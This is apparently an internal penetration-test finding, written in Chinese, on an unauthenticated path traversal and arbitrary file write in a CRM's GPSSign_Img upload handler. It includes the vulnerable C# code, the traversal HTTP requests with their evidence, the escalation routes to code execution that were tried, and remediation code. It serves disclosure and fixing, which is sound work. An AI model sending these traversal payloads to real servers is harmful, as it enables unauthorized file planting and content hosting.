# C-7 未授权任意文件写入（`GPSSign_Img` 路径穿越）

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 9.1 — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`) |
| **漏洞类型** | CWE-22 路径穿越 / CWE-73 外部可控文件名 / CWE-434 |
| **前置条件** | **无**，完全未授权 |
| **影响** | 向应用根目录/`wwwroot` 任意位置写入**任意字节**；落 `wwwroot` 时立即变成未授权内容托管 |
| **位置** | `src/www.Controllers/Upload_File.cs:182-228` |
| **PCAP** | `pcap/C7-unauth-arbitrary-file-write.pcapng`（5.1 KB） |
| **执行日志** | `pcap/C7-unauth-arbitrary-file-write.log` |
| **重放脚本** | `probe_C7.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Upload_File.cs:182-215`，`Cate=GPSSign_Img` 分支：

```csharp
case "GPSSign_Img":
    if (HttpContext.Request.Form.Files.Count > 0)
    {
        // ← UserName 优先从 Query 取，攻击者完全控制
        string text = HttpContext.Request.Query.TryGetValue("UserName", out var value3)
                      ? value3.ToString()
                      : (await sc.Get_UserName());
        string newName = text;

        string text2 = Query.TryGetValue("Name", ...) ? ... : (await sc.Get_Name());

        InlineArray5<string> buffer = default;
        buffer[0] = "GPS_Img";
        buffer[1] = DateTime.Now.ToString("yyyy");
        buffer[2] = DateTime.Now.ToString("MM");
        buffer[3] = DateTime.Now.ToString("dd");
        buffer[4] = newName;                             // ← 未做任何校验

        string filePath = Path.Combine(buffer);          // ← ..\ 在这里被正常折叠
        string text3 = Path.Combine(AppContext.BaseDirectory, "wwwroot", filePath);
        Directory.CreateDirectory(text3);                // ← 在任意位置建目录

        string compressName = DateTime.Now.ToString("HHmmssfff") + extension;
        string tempPath = Path.Combine(text3, "temp" + compressName);

        using (FileStream stream = System.IO.File.Create(tempPath))
        {
            await formFile.CopyToAsync(stream);          // ← 原始字节先落盘，尚未校验内容
        }
        using (Image img = Image.FromFile(tempPath))     // ← 之后才解析（见 H-9）
        {
            ImageWaterMarkText(img, largePath, fileName2, 1, 90, "微软雅黑", 24);
        }
```

三个关键事实：

1. **无需登录** —— `Upload_File` 整个类没有鉴权（同 C-4）；
2. **`Path.Combine` 会正常折叠 `..\`** —— `GPS_Img\yyyy\MM\dd\..\..\..\..\..` 逐级退到 `AppContext.BaseDirectory`；
3. **写入发生在内容校验之前** —— `File.Create` + `CopyToAsync` 先写原文，之后才 `Image.FromFile` 解析；解析失败抛异常，**文件已留在磁盘上**（临时文件删除语句在解析之后，不会执行）。

文件名 `temp<HHmmssfff>.jpg` 由服务端生成，**不能定向覆盖某个已存在文件**（实测覆盖 `Config/Version.config` 失败）—— 这是本漏洞未能直接升级为 RCE 的关键限制。

## 2. 利用与证据

**PCAP 中 3 个请求，全部无 Cookie：**

```http
# ① 写穿到【应用根目录】：吃掉 wwwroot/GPS_Img/yyyy/MM/dd 五段
POST /AJAX/Upload_File.ashx?Cate=GPSSign_Img&UserName=..%5C..%5C..%5C..%5C..&Name=a HTTP/1.1
Content-Type: multipart/form-data

<file: x.jpg, 内容 = WMF 原文>
```

```
http=200
-- 证据: 应用根目录出现 temp*.jpg, 内容为 WMF 原文(d7cd c69a) --
-rw-r--r-- 1 Yxuan 197121 60 Dec  7 19:29 /c/web/6SoftCRM/www/temp192914932.jpg
00000000: d7cd c69a 0000 0000 0000 0000 0000 0100  ................
```

写入的 60 字节与我构造的 WMF 文件**逐字节一致**（`d7cd c69a` 是 WMF placeable header 的魔数），证明是原文写入、未经任何转换。

```http
# ② 写穿到【wwwroot 根】：吃掉 GPS_Img/yyyy/MM/dd 四段
POST /AJAX/Upload_File.ashx?Cate=GPSSign_Img&UserName=..%5C..%5C..%5C..&Name=a HTTP/1.1

http=200
托管文件名: temp192915191.jpg
未授权 GET /temp192915191.jpg -> 200        ← 立即可被未授权取回
```

```http
# ③ 未授权取回（PCAP 中第三条请求）
GET /temp192915191.jpg HTTP/1.1
Host: 127.0.0.1:8088
→ 200
```

PCAP 实际解码：

```
POST  /AJAX/Upload_File.ashx?Cate=GPSSign_Img&UserName=..%5C..%5C..%5C..%5C..&Name=a
POST  /AJAX/Upload_File.ashx?Cate=GPSSign_Img&UserName=..%5C..%5C..%5C..&Name=a
GET   /temp192915191.jpg
```

## 3. 危害

**已在本地复现的能力：**

- 未授权在**应用根目录**建任意目录、写任意字节；
- 未授权写入 `wwwroot` 后**立即可被 `GET` 取回** → 未授权内容托管（钓鱼页、诱饵文件、投放载荷）；
- 写入内容**逐字节可控**，不受 C-4 的 22 项扩展名白名单约束（`.jpg` 后缀写入任意字节）；
- 与 **C-1**（任意读）组合 = "读全库 + 写任意文件"的完整破坏面。

**未能升级为 RCE 的原因（诚实标注）：**

| 路径 | 卡点 |
|---|---|
| 覆盖 `www.dll` / `appsettings.json` | 文件名服务端生成，无法定向覆盖 |
| DLL 搜索顺序劫持 | 原生库进程启动即驻留，无重新解析窗口；且写不了同名 |
| 触发进程重启后重载 | 代码内无 `Environment.Exit` 等自杀原语；本机为手工前台运行，无服务监管 |
| GDI+ 内存破坏 | 见 H-9：需针对 `gdiplus 10.0.19041.1348` 的可用 exploit，本次仅取得可控 OOM |

**一旦补齐任一缺口即等同 RCE** —— 本机 `www.exe` 以 `DESKTOP-POS7OQE\Yxuan`（本机管理员）运行，Windows Defender 实时防护为关闭状态，.NET 默认不校验托管程序集强名称。建议按 RCE 级排期。

## 4. 修复

```csharp
// 1) 只允许安全字符
if (!Regex.IsMatch(newName, @"^[A-Za-z0-9_-]{1,64}$")) { msg.Cate="Err"; break; }

// 2) 固定根目录并做前缀校验
string root = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "wwwroot", "GPS_Img"));
string dir  = Path.GetFullPath(Path.Combine(root, yyyy, MM, dd, newName));
if (!dir.StartsWith(root + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
    { msg.Cate="Err"; break; }
```

补充要求：

1. **加鉴权 + 归属校验** —— `UserName` 不应从 query 取，只能用会话身份；
2. **临时文件放系统 temp 目录**（`Path.GetTempPath()`），不要放应用目录，更不要放 `wwwroot`；
3. **先校验后落盘**：用 `Image.FromStream` 在内存中解码验证，通过后再写最终文件；解码失败不产生任何落盘文件；
4. **落盘目录不可被静态托管**：`GPS_Img` 若需对外提供，走受控下载接口；
5. 该分支同时是 **H-9** 的原生解析器入口，修复时应一并处理。
